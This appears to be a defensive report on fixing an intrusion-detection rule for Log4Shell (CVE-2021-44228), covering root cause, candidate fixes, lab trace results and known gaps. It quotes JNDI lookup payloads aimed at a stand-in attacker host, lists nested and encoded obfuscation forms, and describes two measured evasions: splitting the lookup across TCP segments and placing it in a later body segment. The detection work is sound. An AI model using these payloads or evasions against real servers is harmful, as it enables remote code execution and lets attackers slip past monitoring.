# Rule 77 — Log4Shell (CVE-2021-44228): PARTIAL

Rule 77 is meant to catch Log4Shell: a `${jndi:…}` lookup that an attacker puts in an HTTP request so that a vulnerable Java server loads code from the attacker. The original rule only knew 16 obfuscated spellings and only looked at the URI and the User-Agent, so the plain spelling and any other header went through. The fixed rule reads the whole first segment of the request, undoes the nesting tricks, and alerts on any `${jndi:`. In the lab it catches 10 of 10 lookups (the original: 4) and stays silent on the 4 benign traces and the 4 traces of other rules' attacks. The result is PARTIAL, not complete: a lookup cut across two TCP segments, or placed in a body sent after the headers, is still missed (2 crafted traces, 0 alerts each).

## What was reported

"rule 77 missed an attack: a plain ${jndi:ldap://...} lookup in the User-Agent was not detected. Only obfuscated forms raise an alert; lookups in other request headers are missed as well." (`brief.md`, `feedback.json`)

This is a lab reproduction, not field data. It is not one of the field cases listed in issue #48: it is included so that the false-negative path has a real end-to-end run. The request came with no capture, so the review used the stock check, lab captures, and traces edited or crafted for the purpose (`traces.md`).

## How the attack works and how the rule detects it (added on 2026-11-27, after the run)

_Added for [#62](https://github.com/montimage-projects/security-rule-generator/issues/62), after the run: written from the rule files and this report, with sources limited to those already recorded in the repository. Each rule file gained a matching `Attack:` / `Signal:` / `Sources:` header comment; no rule logic changed._

### Rule 77 — Log4Shell (CVE-2021-44228)

**Attack.** The attacker puts a JNDI lookup such as `${jndi:ldap://attacker/x}` in any part of an HTTP request that the server may log: the URI, the User-Agent or another header. When a vulnerable Apache Log4j 2 logs that string it resolves the lookup, contacts the attacker's LDAP or RMI server and loads Java code from it, which gives remote code execution. Attackers nest lookups (`${${::-j}ndi:…}`, `${lower:j}`, `${env:X:-j}`) or URL-encode them to get past string filters.

**Signal.** HTTP, client to server: the first TCP segment of a request (the one that carries the method) holds, after URL-decoding, lower-casing, removing spaces and resolving nested lookups, an open `${` that starts with `jndi:`, whatever the protocol after it. Distinctive because ordinary requests have no reason to carry a JNDI lookup expression; only a request that quotes the string, such as a search for it, looks the same.

**Rule logic.** Event 1 calls the embedded function `em_check_log4shell_request(http.method, tcp.p_payload, tcp.payload_len)` on the packet that carries the request line and scans that segment only, never past `tcp.payload_len`; it URL-decodes, lower-cases, drops spaces, replaces each closed nested lookup by its value and returns 1 when an open `${` starts with `jndi:`. Event 2, on the same packet, only checks `ip.src != ip.dst` to print the addresses. The review changed this: the upstream rule searched only `http.uri` and `http.user_agent` for 16 fixed obfuscated strings (none of them the plain form, two unmatchable), skipped requests without a User-Agent, and cited CVE-2021-44832 instead of CVE-2021-44228.

**Look-alikes.** A request that quotes a lookup, for example a search for the string itself, alerts too, and so does an unclosed `${jndi:` (not tested on real traffic). A reply that quotes the string does not alert, since only request segments are read (crafted documentation download: 0 alerts); benign browsing, text with JNDI words and shell variables gave 0 alerts. Nikto scans, trojan URIs, long User-Agents and an EICAR upload stay silent.

**Evasions.** Measured: a lookup split across two TCP segments is missed, and so is a lookup in a later segment of the request such as a POST body sent after the headers (one crafted trace each, 0 alerts). Not tested: TLS, HTTP/2, HTTP the DPI does not classify, double URL-encoding, Unicode case tricks, and a segment larger than the capture snap length.

**Sources.**
- Attack: https://nvd.nist.gov/vuln/detail/CVE-2021-44228 — NVD record: JNDI features of Apache Log4j 2 do not protect against attacker-controlled LDAP and other JNDI endpoints, so an attacker who controls a logged string can run code
- Attack: https://github.com/nhnghia/log4shell-pcaps — the lookup forms (plain, nested, encoded) the rule was measured against
- Detection: none found — searched: the run's report.md, research.md, README.md and brief.md, landing-page/data/attack-references.json

**References.** Added on 2026-11-27 for #51, after the run: ids taken only from this bundle's files and `landing-page/data/attack-references.json`, without a web search.
- ATT&CK: T1190 https://attack.mitre.org/techniques/T1190/ — Exploit Public-Facing Application
- CVE: CVE-2021-44228 https://nvd.nist.gov/vuln/detail/CVE-2021-44228 — JNDI features of Apache Log4j 2 do not protect against attacker-controlled LDAP and other JNDI endpoints, so an attacker who controls a logged string can run code


## Root cause

Class: `logic_error`, with an `attribute_gap` for headers other than the User-Agent.

- The rule searches the lower-cased, URL-decoded text for one of 16 fixed strings. None is the plain `${jndi:ldap://`. All end in `ldap://` or `rmi://`. Two contain `DOESNOTEXIST` in upper case and can never match lower-cased text: on a trace with one request per listed string the original gives 14 alerts for 16 requests.
- It reads `http.uri` and `http.user_agent` only. MMT-DPI declares a generic `http.header` attribute, but the rule compiler rejects it (`Data type for http.header has not implemented yet`, `attribute-probe.txt`), so no dissected attribute gives a rule an arbitrary header.
- Because event 1 names both attributes, the engine evaluates it only on packets that have both. A request without a User-Agent is never inspected: 0 alerts on `uri-no-user-agent`.
- The description cites CVE-2021-44832, a different Log4j flaw.

Reproduced with the original rule: 4 alerts on the 10-lookup trace, 0 on the plain User-Agent lookup, 0 on the lookup in another header.

## Fix options

Four candidates were built and measured on the same traces (`candidates.txt`; discussion in `research.md`).

| Option | 10-lookup trace | Crafted attacks caught (of 6) | Benign traces alerting (of 8) | Trade-off | Decision |
|---|---|---|---|---|---|
| A — add the plain strings to the list, fix the two dead ones | 9 | 0 | 0 | smallest change; still a closed list, still two attributes | rejected |
| B — resolve nested lookups, then match any `${jndi:`; same two attributes | 9 | 1 | 0 | no list to maintain; other headers and requests without User-Agent still missed | rejected |
| C — the same matcher on the first segment of the request | 10 | 4 | 0 | covers the URI and every header; reads raw bytes, so what is outside that segment is missed | **chosen** |
| D — the same matcher on every HTTP payload packet | 10 | 5 | 1 | also sees a late body; runs on replies too and alerts when a page quotes the string | rejected |

## The fix

`rules/77.log4shell_attack.xml`, same property id 77, same two-event shape.

- Event 1 is now `em_check_log4shell_request(http.method, tcp.p_payload, tcp.payload_len)`: it runs on the packet that carries the request line and scans that segment, never past `tcp.payload_len`.
- The matcher URL-decodes, lower-cases and drops spaces as before, replaces each closed nested lookup by its value (`${::-j}` → `j`, `${lower:j}` → `j`, `${env:X:-}` → nothing, `${date:'j'}` → `j`), and reports a match when an open `${` starts with `jndi:`. Any protocol matches.
- The description now cites CVE-2021-44228.
- A comment at the top of the file says it is a modified copy of the upstream rule, what changed and when.
- No GNU extension is used. A segment without `$` or `%24` is left after one scan with no allocation.

## Checks

| Check | Command / evidence | Observed | Status |
|---|---|---|---|
| Report valid | `validate_feedback.py feedback.json --original <upstream rule>` | `RESULT VALID`, 3 warnings (optional evidence absent) | PASS |
| DPI declared | `dpi_lookup.py check …` (`attribute-probe.txt`) | 7/7 found | PASS |
| DPI extracted | `probe_attrs.sh` on the 10-lookup trace (`attribute-probe.txt`) | `http.method` 10 packets, `tcp.p_payload` 20, `tcp.payload_len` 130; `http.header` cannot be used in a rule | PASS (gap noted) |
| Compile | `recall_guard.sh` | original built; fixed built with `-Werror` | PASS |
| Runtime + memory | `recall-guard.txt` | `PASS valgrind 27 run(s) clean`, one run per trace | PASS |
| Complaint reproduced | original rule on `lookups-10` | 4 alerts for 10 lookups | PASS |
| Expected count (10 named forms) | `--expect-attack lookups-10=10` | 4 → 10 | PASS |
| No recall loss | 4 forms the original caught, `stock-check-77`, `old-list-16` | 1 → 1 each; 1 → 1; 14 → 16 | PASS |
| Forms outside the lab trace | 4 crafted traces | 0 → 1 each | PASS |
| Evasions | `split-two-segments`, `body-second-segment` | 0 → 0 each, expected 1 | FAIL (`EXPECT_NOT_MET`, `KNOWN_EVASION`) |
| False positives | 4 benign traces | 0 → 0 each | PASS |
| Other rules' traffic | 4 `--silent` traces (Nikto scan, trojan URIs, long User-Agent, EICAR upload) | 0 → 0 each | PASS |
| Regression, other rules | `regression_snapshot.sh` twice + `regression_diff.py` | 36 checks, 95 rules; no alert line of another rule changed | PASS |
| Regression, rule 77 | `regression_diff.py --id 77 --classes regression-classes.txt` | 1 attack check, 1 → 1; `VERDICT COMPLETE` | PASS |
| Run time | — | not measured | UNTESTED |

Status: `recall_guard.sh` says `VERDICT PARTIAL (EXPECT_NOT_MET, KNOWN_EVASION)`, `regression_diff.py` says `VERDICT COMPLETE`. The worst of the two is PARTIAL.

## Results per trace

Alert counts of rule 77, from `recall-guard.txt`. before = original rule, after = fixed rule.

| Trace label | Kind | before | after |
|---|---|---|---|
| `lookups-10` (lab, 10 lookups) | attack | 4 | 10 |
| `plain-ldap-ua` | attack | 0 | 1 |
| `urlenc-ldap-uri` | attack | 0 | 1 |
| `plain-rmi-ua` | attack | 0 | 1 |
| `plain-dns-ua` | attack | 0 | 1 |
| `lower-nested-ua` | attack | 1 | 1 |
| `default-nested-ua` | attack | 1 | 1 |
| `lower-upper-nested-ua` | attack | 1 | 1 |
| `env-default-ua` | attack | 0 | 1 |
| `urlenc-default-rmi-uri` | attack | 1 | 1 |
| `plain-ldap-other-header` | attack | 0 | 1 |
| `stock-check-77` (stock check) | attack | 1 | 1 |
| `old-list-16` (crafted, 16 requests) | attack | 14 | 16 |
| `uri-no-user-agent` (crafted) | attack | 0 | 1 |
| `plain-ldaps-referer` (crafted) | attack | 0 | 1 |
| `date-nested-ua` (crafted) | attack | 0 | 1 |
| `sys-default-mixed-case` (crafted) | attack | 0 | 1 |
| `split-two-segments` (crafted) | attack, evasion | 0 | 0 |
| `body-second-segment` (crafted) | attack, evasion | 0 | 0 |
| `benign-http` (lab) | benign | 0 | 0 |
| `benign-jndi-words` (crafted) | benign | 0 | 0 |
| `benign-shell-vars` (crafted) | benign | 0 | 0 |
| `benign-doc-download` (crafted) | benign | 0 | 0 |
| `other-nikto-scan` (lab) | other rule's traffic, must stay silent | 0 | 0 |
| `other-trojan-uris` (lab) | other rule's traffic, must stay silent | 0 | 0 |
| `other-long-user-agent` (lab) | other rule's traffic, must stay silent | 0 | 0 |
| `other-eicar-upload` (lab) | other rule's traffic, must stay silent | 0 | 0 |

The ten labels from `plain-ldap-ua` to `plain-ldap-other-header` are the ten requests of `lookups-10`, one capture each.

## Regression on the stock checks

`regression-before.txt`, `regression-after.txt`, `regression-diff.txt`.

- 36 stock checks, 95 rules, in both snapshots.
- No alert line of any other rule changed.
- Rule 77 alerts on one stock check, `77.log4shel_ldap_uri_params_ev0_1request`, classed attack: 1 alert before, 1 after. The alert text changed (new description, and event 1 now prints `http.method`, `tcp.payload_len` and the start of `tcp.p_payload` instead of `http.uri` and `http.user_agent`).
- Rule 77 alerts on none of the 35 other checks, before or after.
- Expect file an upstream pull request must update: `check/expect/77.log4shel_ldap_uri_params_ev0_1request.csv`.

## Artifacts

- Fixed rule: `rules/77.log4shell_attack.xml`
- Original: `rules/77.log4shell_attack.upstream.xml`
- Report input: `feedback.json`, `brief.md`
- Measurements: `recall-guard.txt`, `candidates.txt`, `attribute-probe.txt`, `regression-before.txt`, `regression-after.txt`, `regression-diff.txt`, `regression-classes.txt`
- Traces: `traces.md`, `craft_traces.py` (no capture is stored)
- Notes: `research.md`
- Test bed: mmt-security v1.2.20 (clean upstream), MMT-DPI 1.7.10, Linux container without network; valgrind 3.22.0, tshark 4.2.2, scapy 2.5.0

## Limits and assumptions

- Known evasion, measured: a lookup split over two TCP segments is not seen (`split-two-segments`, 0 alerts). The engine gives a rule one segment at a time. The original rule has the same limit.
- Known evasion, measured: a lookup in a later segment of the request is not seen, for example a POST body sent after the headers (`body-second-segment`, 0 alerts). Only the segment that carries the method is read. A body in the same segment as the headers is read (`benign-shell-vars` exercises that path on the benign side only; no attack trace covers it).
- Not covered by any trace: TLS, HTTP/2, HTTP that the DPI does not classify, double URL-encoding, Unicode case tricks, a segment larger than the capture snap length.
- The matcher is wider than Log4j: an unclosed `${jndi:` and a `${jndi:` with spaces inside both match, as the original strings did. Any request that quotes a lookup alerts, for example a search for the string itself. A reply that quotes it does not (`benign-doc-download`, 0).
- The alert now prints the first bytes of the request segment. Operators who forward alerts should know it can show header values.
- Benign evidence is one lab browsing session, three crafted requests and four traces of other attacks. It is not production traffic.
- The lab server is nginx and executes nothing: the traces show the attempt, not a successful exploit.
- Memory safety was checked with valgrind only; the harness has no ASan path.
- Run time was not measured.

## Decision

Tuning is not needed. Propose the fixed rule upstream (Montimage/mmt-security) in a pull request that:

1. replaces `rules/77.log4shell_attack.xml`;
2. updates `check/expect/77.log4shel_ldap_uri_params_ev0_1request.csv` (same count, new alert text);
3. states the two evasions above.

The evasions cannot be closed in the rule. They need the engine to hand a rule a reassembled request (stream reassembly), or MMT-DPI and the rule compiler to expose every header and the body to rules; that is a request for those projects, not for this rule. Until then the status stays PARTIAL.
